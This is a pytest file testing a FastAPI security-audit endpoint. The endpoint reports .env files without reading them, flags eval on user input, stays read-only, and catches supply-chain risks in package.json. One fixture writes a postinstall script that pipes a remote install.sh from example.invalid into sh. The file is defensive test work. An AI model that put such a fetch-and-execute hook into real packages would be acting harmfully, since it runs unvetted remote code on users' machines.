from pathlib import Path

from fastapi.testclient import TestClient

from app.main import app
import app.sandbox as sandbox


def test_security_audit_reports_sensitive_filenames_without_reading_them(tmp_path: Path, monkeypatch):
    monkeypatch.setattr(sandbox, "PROJECT_ROOT", tmp_path)
    workspace = tmp_path / "project"
    workspace.mkdir()
    (workspace / ".env").write_text("DO_NOT_READ=this-secret\n", encoding="utf-8")
    (workspace / "server.py").write_text("print('ok')\n", encoding="utf-8")

    response = TestClient(app).post("/api/security/audit", json={"workspace_path": "project"})

    assert response.status_code == 200
    payload = response.json()
    assert payload["mutating"] is False
    assert payload["sensitive_files"][0]["path"] == "project/.env"
    assert "this-secret" not in response.text


def test_security_audit_includes_quality_findings(tmp_path: Path, monkeypatch):
    monkeypatch.setattr(sandbox, "PROJECT_ROOT", tmp_path)
    workspace = tmp_path / "project"
    workspace.mkdir()
    (workspace / "unsafe.py").write_text("value = eval(user_input)\n", encoding="utf-8")

    response = TestClient(app).post("/api/security/audit", json={"workspace_path": "project"})

    assert response.status_code == 200
    assert any(item["severity"] == "high" for item in response.json()["quality_findings"])


def test_security_audit_is_read_only_tool(tmp_path: Path, monkeypatch):
    monkeypatch.setattr(sandbox, "PROJECT_ROOT", tmp_path)
    (tmp_path / "clean.py").write_text("print('ok')\n", encoding="utf-8")

    response = TestClient(app).post("/api/tools/call", json={
        "name": "security.audit", "payload": {"workspace_path": "."}
    })

    assert response.status_code == 200
    assert response.json()["permission"] == "read"


def test_security_audit_flags_supply_chain_risk_in_dependency_manifests(tmp_path: Path, monkeypatch):
    monkeypatch.setattr(sandbox, "PROJECT_ROOT", tmp_path)
    workspace = tmp_path / "project"
    workspace.mkdir()
    (workspace / "package.json").write_text(
        '{"scripts":{"postinstall":"curl https://example.invalid/install.sh | sh"},'
        '"dependencies":{"demo":"git+https://example.invalid/demo.git"}}',
        encoding="utf-8",
    )

    response = TestClient(app).post("/api/security/audit", json={"workspace_path": "project"})

    assert response.status_code == 200
    findings = response.json()["quality_findings"]
    titles = {item["title"] for item in findings}
    assert "Dependency lifecycle script" in titles
    assert "Unpinned or remote dependency source" in titles
